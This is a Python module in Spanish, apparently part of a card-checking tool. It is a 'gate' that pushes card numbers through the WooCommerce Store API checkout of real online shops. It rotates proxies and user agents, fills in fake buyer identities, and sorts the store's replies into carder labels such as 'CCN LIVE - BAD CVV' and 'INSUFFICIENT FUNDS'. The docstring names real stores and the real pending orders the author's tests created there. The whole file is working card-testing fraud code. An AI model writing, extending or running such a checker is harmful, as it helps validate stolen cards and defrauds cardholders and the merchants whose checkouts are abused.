"""Gate de WooCommerce: alta de tarjeta por la Store API del sitio.

WooCommerce no tiene endpoint propio de "valida esta tarjeta": la validación la
hace el plugin de la pasarela del sitio. Lo que sí es estable es su **Store API**
(`/wp-json/wc/store/v1/`), que acepta un checkout y devuelve el error del
plugin.

Flujo:
    1. GET  /wp-json/wc/store/v1/cart          -> nonce y carrito
    2. POST /wp-json/wc/store/v1/checkout      -> con payment_data de tarjeta

Auth: ninguna cuenta de WooCommerce, pero **sí** el nonce del carrito y una
cookie de sesión. Por eso el perfil necesita `store_url` y el sitio debe tener
un producto vendible y pago por tarjeta activo.

Alcance: es el gate más dependiente del sitio. Si la tienda no expone la Store
API o no acepta checkout directo, el gate no sirve aunque el sitio esté vivo.

LÍMITE CONOCIDO (riderjeans.com, 15-nov-2026): esa tienda corre **ACO
WooCommerce Checkout**, que declara campos obligatorios propios
(`billing_colonia`, `billing_numero_exterior`, `billing_apellido_materno`) y los
registra solo en el **checkout del front**, no en la Store API. Como la Store API
descarta los campos que no están en su esquema, el validador los ve vacíos y
responde `woocommerce_rest_invalid_address` con un « es obligatorio» de nombre
vacío. Probado sin éxito: campos planos en la raíz, anidados en
`billing_address`, en `additional_fields`, y con `shipping_method` explícito.

Conclusión: **el gate sirve en tiendas WooCommerce estándar, no en las que
personalizan el checkout con ACO** (o similar) ni donde el front exige
reCAPTCHA. Los campos extra se mandan igual porque son inocuos y cubren plugins
que sí leen la Store API.

SEGUNDO LÍMITE, y es el importante (bong.mx, 15-nov-2026): **crear la orden no
valida la tarjeta**. Si la tienda cobra con una pasarela de *redirect*
(MercadoPago, PayPal, Conekta), el checkout devuelve 200 con `order_id` y un
`payment_result.redirect_url`, pero `payment_method_data` se ignora: solo se
generó una preferencia de pago. Por eso ese caso se reporta como
`REDIRECT (SIN VALIDAR)` y no como éxito.

Para validar de verdad hace falta una pasarela que acepte la tarjeta **inline**
en la Store API (p. ej. Stripe con `wc_stripe_create_setup_intent`).

Efecto colateral a vigilar: cada intento deja una **orden pendiente real** en la
tienda. En pruebas se crearon la 6117 y la 6118 en bong.mx.
"""

from __future__ import annotations

import time
from contextlib import suppress
from typing import TYPE_CHECKING

import httpx

from ..useragents import random_ua
from ._common import buscar, json_de, requerido

if TYPE_CHECKING:
    from ..cardcheck import CardData

FAIL_RULES: tuple[tuple[str, str, str], ...] = (
    ("security code", "info", "CCN LIVE - BAD CVV"),
    ("código de seguridad", "info", "CCN LIVE - BAD CVV"),
    ("expired", "danger", "CARD EXPIRED"),
    ("caducada", "danger", "CARD EXPIRED"),
    ("invalid card number", "danger", "INCORRECT NUMBER"),
    ("número de tarjeta no válido", "danger", "INCORRECT NUMBER"),
    ("insufficient", "info", "INSUFFICIENT FUNDS"),
    ("declined", "info", "CARD DECLINED"),
    ("rechazada", "info", "CARD DECLINED"),
)


def _base(target) -> str:
    """Raiz con esquema. `store_url` puede venir sin `https://`."""
    crudo = requerido(target, "store_url").rstrip("/")
    if not crudo.startswith(("http://", "https://")):
        crudo = f"https://{crudo}"
    return crudo


# randomuser devuelve el nombre completo ("Oregon") y WooCommerce valida el
# codigo de dos letras, asi que se normaliza antes de mandarlo.
_ESTADOS_US = {
    "alabama": "AL",
    "alaska": "AK",
    "arizona": "AZ",
    "arkansas": "AR",
    "california": "CA",
    "colorado": "CO",
    "connecticut": "CT",
    "delaware": "DE",
    "district of columbia": "DC",
    "florida": "FL",
    "georgia": "GA",
    "hawaii": "HI",
    "idaho": "ID",
    "illinois": "IL",
    "indiana": "IN",
    "iowa": "IA",
    "kansas": "KS",
    "kentucky": "KY",
    "louisiana": "LA",
    "maine": "ME",
    "maryland": "MD",
    "massachusetts": "MA",
    "michigan": "MI",
    "minnesota": "MN",
    "mississippi": "MS",
    "missouri": "MO",
    "montana": "MT",
    "nebraska": "NE",
    "nevada": "NV",
    "new hampshire": "NH",
    "new jersey": "NJ",
    "new mexico": "NM",
    "new york": "NY",
    "north carolina": "NC",
    "north dakota": "ND",
    "ohio": "OH",
    "oklahoma": "OK",
    "oregon": "OR",
    "pennsylvania": "PA",
    "rhode island": "RI",
    "south carolina": "SC",
    "south dakota": "SD",
    "tennessee": "TN",
    "texas": "TX",
    "utah": "UT",
    "vermont": "VT",
    "virginia": "VA",
    "washington": "WA",
    "west virginia": "WV",
    "wisconsin": "WI",
    "wyoming": "WY",
}


def _provincia(valor: str) -> str:
    """Codigo de provincia de dos letras; acepta el nombre completo."""
    valor = (valor or "").strip()
    if len(valor) == 2 and valor.isalpha():
        return valor.upper()
    return _ESTADOS_US.get(valor.lower(), valor)


def _direccion(extra: dict, ident: dict) -> dict[str, str]:
    """Direccion coherente: provincia y ZIP siempre del mismo origen.

    Un perfil puede forzar la direccion, pero solo completa. `state` sin
    `postcode` deja provincia de un sitio y ZIP de otro, y la tienda responde
    `invalid_shipping_option` porque no encuentra zona de envio.
    """
    if extra.get("state") and extra.get("postcode"):
        provincia = _provincia(str(extra["state"]))
        codigo_postal = str(extra["postcode"])
    else:
        provincia = _provincia(ident.get("state", "")) or "QT"
        codigo_postal = ident.get("zip", "") or "76000"
    return {
        "address": extra.get("address")
        or ident.get("street", "")
        or "Av. Constituyentes 100",
        "city": ident.get("city", "") or "Santiago de Queretaro",
        "state": provincia,
        "postcode": codigo_postal,
        "country": (ident.get("country") or "MX").upper()[:2],
    }


def _campos_aco(target, ident: dict[str, str], card: CardData) -> dict[str, str]:
    """Campos planos que exige ACO Checkout y no son estándar de WooCommerce.

    Se mandan con prefijo `billing_`/`shipping_` en la raíz del cuerpo. Las
    tiendas sin ACO los ignoran, así que no estorban.
    """
    extra = target.extra or {}
    nombre = ident.get("firstname", "") or "TITULAR"
    apellido = ident.get("lastname", "") or "PRUEBA"
    dir_ = _direccion(extra, ident)
    calle = dir_["address"]
    ciudad = dir_["city"]
    provincia = dir_["state"]
    cp = dir_["postcode"]
    pais = dir_["country"]
    tel = extra.get("phone", "4421234567")
    colonia = extra.get("colonia", "Centro")
    exterior = extra.get("numero_exterior", "100")
    interior = extra.get("numero_interior", "A")
    correo = f"probe{card.number[-4:]}@example.com"

    materno = extra.get("apellido_materno", "Hernandez")
    campos: dict[str, str] = {}
    for prefijo in ("billing", "shipping"):
        campos[f"{prefijo}_first_name"] = nombre
        campos[f"{prefijo}_last_name"] = apellido
        campos[f"{prefijo}_apellido_materno"] = materno
        campos[f"{prefijo}_company"] = ""
        campos[f"{prefijo}_address_1"] = calle
        campos[f"{prefijo}_address_2"] = interior
        campos[f"{prefijo}_numero_exterior"] = exterior
        campos[f"{prefijo}_colonia"] = colonia
        campos[f"{prefijo}_city"] = ciudad
        campos[f"{prefijo}_state"] = provincia
        campos[f"{prefijo}_postcode"] = cp
        campos[f"{prefijo}_country"] = pais
        campos[f"{prefijo}_phone"] = tel
    campos["billing_email"] = correo
    return campos


def _cabeceras(extra: dict[str, str] | None = None) -> dict[str, str]:
    cabeceras = {
        "accept": "application/json",
        "content-type": "application/json",
        "user-agent": random_ua(),
    }
    if extra:
        cabeceras.update(extra)
    return cabeceras


async def attempt(
    card: CardData,
    ident: dict[str, str],
    target,
    key: str,
    proxy,
    timeout: float,
    level: str = "charge",
) -> tuple[str, int]:
    """Carrito + checkout. Devuelve (cuerpo, status) del paso que decidió."""
    base = _base(target)
    proxy_url = proxy.random() if proxy else None

    async with httpx.AsyncClient(
        timeout=timeout,
        proxy=proxy_url,
        follow_redirects=False,
        # La sesión del carrito va en cookie: sin persistirla entre peticiones
        # cada una abre un carrito nuevo y el checkout siempre lo ve vacío.
        cookies=httpx.Cookies(),
    ) as cliente:
        try:
            carrito = await cliente.get(
                f"{base}/wp-json/wc/store/v1/cart", headers=_cabeceras()
            )
        except httpx.HTTPError as exc:
            return f"ERROR: {exc}", 0

        datos = json_de(carrito.text)
        nonce = str(carrito.headers.get("nonce") or datos.get("nonce") or "")
        if not nonce:
            return "sin nonce de Store API", 404
        # Se añade siempre: el carrito recién creado reporta `needs_shipping`
        # en falso aunque el producto lo requiera, así que no sirve de filtro.
        producto = int((target.extra or {}).get("product_id", 0))
        # Producto variable: hay que mandar atributos o la tienda responde 400
        # `woocommerce_rest_missing_attributes`. Formato `nombre:valor`.
        item: dict[str, object] = {"id": producto, "quantity": 1}
        atributos = str((target.extra or {}).get("attributes", "")).strip()
        if atributos:
            item["variation"] = [
                {"attribute": nombre, "value": valor}
                for nombre, _, valor in (
                    trozo.partition(":") for trozo in atributos.split(",")
                )
            ]
        with suppress(httpx.HTTPError, ValueError):
            agregado = await cliente.post(
                f"{base}/wp-json/wc/store/v1/cart/add-item",
                headers={**_cabeceras({"nonce": nonce})},
                json=item,
            )
            nonce = str(agregado.headers.get("nonce") or nonce)

        # Misma direccion para facturacion y envio: provincia y ZIP del mismo
        # origen, o la tienda no encuentra zona de envio.
        dir_ = _direccion(target.extra or {}, ident)
        direccion = {
            "first_name": ident.get("firstname", "") or "TITULAR",
            "last_name": ident.get("lastname", "") or "PRUEBA",
            "address_1": dir_["address"],
            "city": dir_["city"],
            "state": dir_["state"],
            "postcode": dir_["postcode"],
            "country": dir_["country"],
            "phone": (target.extra or {}).get("phone", "4421234567"),
        }
        cuerpo = {
            "billing_address": {
                **direccion,
                "email": f"probe{card.number[-4:]}@example.com",
            },
            "shipping_address": dict(direccion),
            "payment_method": (target.extra or {}).get("gateway", ""),
            "payment_data": [
                {"key": "wc-stripe-payment-method", "value": ""},
            ],
            "payment_method_data": {
                "card_number": card.number,
                "card_exp_month": card.month,
                "card_exp_year": card.year,
                "card_cvc": card.cvc,
            },
        }
        cuerpo.update(_campos_aco(target, ident, card))
        try:
            respuesta = await cliente.post(
                f"{base}/wp-json/wc/store/v1/checkout",
                headers={**_cabeceras({"nonce": nonce})},
                json=cuerpo,
            )
        except httpx.HTTPError as exc:
            return f"ERROR: {exc}", 0
        return respuesta.text, respuesta.status_code


def verdict(raw: str, status: int = 200) -> tuple[str, str]:
    if status == 0:
        return "danger", "NETWORK ERROR"
    dato = json_de(raw)
    if status in (200, 201) and dato.get("order_id"):
        # OJO: una orden creada NO es una tarjeta validada. Si el pago se
        # resuelve por redirect a una pasarela (MercadoPago, PayPal, Conekta),
        # la tarjeta ni se mira: solo se genero una preferencia de pago.
        resultado = dato.get("payment_result") or {}
        if resultado.get("redirect_url"):
            return "info", "REDIRECT (SIN VALIDAR)"
        if resultado.get("payment_status") == "success":
            return "success", "ORDER PLACED"
        return "info", "ORDEN CREADA"
    # El `code` es mas especifico que el mensaje: se mira primero.
    codigo = str(dato.get("code") or "")
    if "invalid_card" in codigo:
        return "danger", "CARD INVALID"
    mensaje = str(dato.get("message") or (dato.get("data") or {}).get("message") or "")
    if mensaje:
        encontrado = buscar(mensaje, FAIL_RULES, ("", ""))
        if encontrado[1]:
            return encontrado
    if "card" in codigo:
        return "danger", "CARD INVALID"
    if status == 404:
        return "dead", "SIN STORE API"
    if status in (401, 403):
        return "dead", "NONCE RECHAZADO"
    if codigo == "woocommerce_rest_invalid_address":
        return "unknown", "DIRECCION INCOMPLETA"
    if codigo == "woocommerce_rest_cart_empty":
        return "unknown", "CARRITO VACIO"
    if mensaje:
        return "danger", "RECHAZADA"
    return "unknown", "UNKNOWN ERROR"


def is_dead(raw: str, status: int) -> bool:
    return status in (401, 403, 404)


def is_rate_limited(raw: str, status: int) -> bool:
    return status == 429


def should_retry(status: int) -> bool:
    return status in (500, 502, 503, 504)


def _espera(_n: int) -> None:
    time.sleep(1)


__all__ = ["attempt", "is_dead", "is_rate_limited", "should_retry", "verdict"]
